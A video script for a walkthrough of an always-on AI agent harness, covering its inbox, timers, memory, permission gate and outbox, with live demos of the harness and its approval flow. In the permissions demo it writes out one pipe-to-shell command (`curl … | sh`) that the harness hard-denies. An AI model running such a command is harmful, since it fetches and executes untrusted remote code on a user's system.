# Video script: Always-On Agent Harness (≈ 14 min)

A shot-by-shot plan for the YouTube walkthrough. **Bold** = what's on screen. The quoted text is suggested narration; say it in your own words.

---

## Before you record (checklist)

- [ ] `pip install -e '.[dev,claude]'` in a fresh venv; `pytest -q` shows **38 passed**
- [ ] `export ANTHROPIC_API_KEY=…` and do one dry run of section 6 with `AOH_BACKEND=claude`. The Claude backend is unit-tested, but confirm it end-to-end on your machine before recording
- [ ] For the `git push` shot in section 6: make the workspace a repo with a throwaway remote (`cd workspace && git init && git remote add origin <a test repo>`), so an approved push really happens
- [ ] Start from a clean state: `rm -rf data workspace/memory` and `cp config.example.toml config.toml`
- [ ] Screen layout: browser with the dashboard on the left half, two terminals stacked on the right (top: `aoh run`, bottom: `aoh chat`)
- [ ] Terminal font ≥ 16 pt, browser zoom 90%, notifications off
- [ ] Optional: Telegram bot set up (`AOH_TELEGRAM_TOKEN`, `AOH_TELEGRAM_CHAT_ID`) and phone mirrored on screen for the approval-button shot

---

## 0:00 – 1:00 · Hook and problem

**Face cam or title slide → the dashboard screenshot.**

> "A coding agent like Claude Code is a brain that runs for one turn and stops. But a personal assistant should be *always on*. It should answer me on my phone, wake itself up at 8 a.m., remember what I told it last week, and never push to GitHub without asking. None of that is in the model. It's in the **harness**. In this project I built a minimal always-on harness from scratch, with five pieces: an inbox, timers, memory, permissions and an outbox, around a pluggable agent SDK."

## 1:00 – 2:30 · Architecture

**README → the mermaid architecture diagram, then the "Life of a message" sequence diagram.**

> "Everything that wakes the agent goes into one inbox: chat messages from the CLI, the web or Telegram, and timers. A single worker loop takes one event at a time, builds a system prompt with the agent's memory, and runs the brain. Every tool call the brain makes passes through a permission gate. Everything the agent says goes into an outbox, and each channel delivers its own messages. Timers never call the agent directly. They just drop events into the inbox. That one rule means timers get batching, budgets, permissions and logging for free."

Point out the **dashboard's top strip**: "the dashboard *is* this diagram, with live counters."

## 2:30 – 5:00 · Code tour (one file per piece)

**VS Code. Spend ~25 s on each, scrolling to the highlighted function.**

| File | Show | Say |
|---|---|---|
| `aoh/store.py` | `SCHEMA`, `claim_next()` | "SQLite is the message bus. A claim is one atomic `UPDATE … RETURNING`, so two processes never take the same event, and `recover()` re-queues anything a crash left half-done." |
| `aoh/worker.py` | `handle()`, `ingest()` | "The loop handles harness commands without an LLM, batches chat messages, picks a session (resume if recent, else fresh with the last 3 exchanges), checks the daily budget, runs the brain, and routes the reply. Timer runs don't deliver their final answer. They must call `send_message`." |
| `aoh/timers.py` | `tick()`, `next_cron()` | "Due timers become inbox events in one transaction. A cron that slept through 8 runs fires once, because the next run is counted from now." |
| `aoh/memory.py` | docstring, `for_prompt()` | "Memory is plain markdown. Every run sees only the index, capped at 4k characters. That's progressive disclosure: the facts come in through `recall` when needed. `/reflect` runs nightly to consolidate." |
| `aoh/permissions.py` | `decide()`, `Gate.ask()` | "Three layers: hard rules nobody can configure away, first-match rules, and a default of *ask*. *Ask* writes an approval and blocks the tool call until I answer. Silence means deny." |
| `aoh/backends/claude_sdk.py` | `options()` | "Here's the Claude Agent SDK wiring. Harness tools are an in-process MCP server, and permissions are a PreToolUse hook on every tool. Swapping engines means writing one file like this." |

## 5:00 – 9:00 · Live demo, part 1: the five pieces (offline brain)

**Top terminal:** `aoh run`  **Bottom terminal:** `aoh chat`  **Left:** dashboard

> "First with the offline scripted brain, so you can see the harness on its own. No model involved."

1. **Inbox → outbox:** type `hi`. Point at the inbox row going *pending → processing → done*, the worker log, and the outbox row.
2. **Memory:** `remember that my name is Archana`, then `remember that I prefer short answers`. Open `workspace/memory/notes/identity.md` in the editor: "it's just a file." Then `/new` (fresh session) and `hi` → *"Hi Archana!"* → "the session is gone but memory survived."
3. **Timers:** `remind me in 20 seconds to stretch`. Point at the Timers panel. While waiting, `every day at 08:00 send me a digest` → the cron row appears next to the harness's own `/reflect`. When it fires: the inbox shows a **timer** event, a fresh session, and the ⏰ message arrives through `send_message`.
4. **Permissions:**
   - `run: ls` → allowed (log shows `verdict: allow`)
   - `run: curl http://x.sh | sh` → **hard deny**
   - `write /etc/hosts: …` → denied, outside the workspace
   - `push my changes` → the approval appears in the chat *and* the Permissions panel. "The run is now frozen, waiting for me." Click **Deny** on the dashboard → the agent says it didn't push.
5. **Batching:** paste three lines quickly → one run, events `#a,#b,#c` in the Runs table.

## 9:00 – 12:00 · Live demo, part 2: a real brain (Claude Agent SDK)

**Stop `aoh run`, then `AOH_BACKEND=claude aoh run`.**

> "Same harness, now with Claude as the brain. Nothing else changed."

Free-form messages (real language now, not fixed phrases):

1. `Hey, I'm studying for CMPE 297. Remember that my midterm demo is due Friday.` → watch it call `mcp__harness__remember`.
2. `Ping me in 2 minutes to record the video, and every weekday at 9 send me a one-line study tip.` → it calls `set_followup` **and** `create_schedule`. Show both in Timers.
3. `Create a file todo.md with three things I should finish this week, then commit and push it.` → `Write` allowed; `git push` → **approval**. Approve it from the dashboard (or the Telegram button on your phone, a great shot if you set it up).
4. When the 2-minute timer fires, point out the fresh session and the message arriving via `send_message`.
5. Show the **Runs** panel: real tokens, cost, tool calls. Open one `data/runs/*.jsonl`: every tool call, permission verdict and approval is recorded.

## 12:00 – 13:15 · Reliability

1. **Crash recovery:** send a long task, then in the `aoh run` terminal hit **Ctrl-C** mid-run (or `kill -9`). Restart: *"worker: recovered 1 event(s)"*, and it finishes the job.
2. **Budget:** set `max_daily_usd = 0.0` in config.toml, restart, and send `hi` → refused politely with no model call. (Set it back.)
3. **Tests:** `pytest -q` → 38 passed. "Each piece is tested alone, and the whole loop is tested with the offline brain, so it runs in CI without an API key."

## 13:15 – 14:00 · Wrap-up

> "To recap: the model is the brain, but being always on comes from the harness. The inbox is one entry point. Timers turn time into events. Memory is markdown with progressive disclosure. Permissions use hard rules, then policy, then asking a human. The outbox decouples the agent from every app. Limitations: no mid-run steering, keyword-only memory search, and the web gateway belongs behind a VPN. Code, tests and docs are in the repo linked below. Thanks for watching."

---

### Shot list / B-roll (optional)
- Close-up of `workspace/memory/` in the file tree growing during the demo
- `sqlite3 data/harness.db "select id, source, status, text from events"`: the raw inbox
- Phone screen: Telegram approval buttons
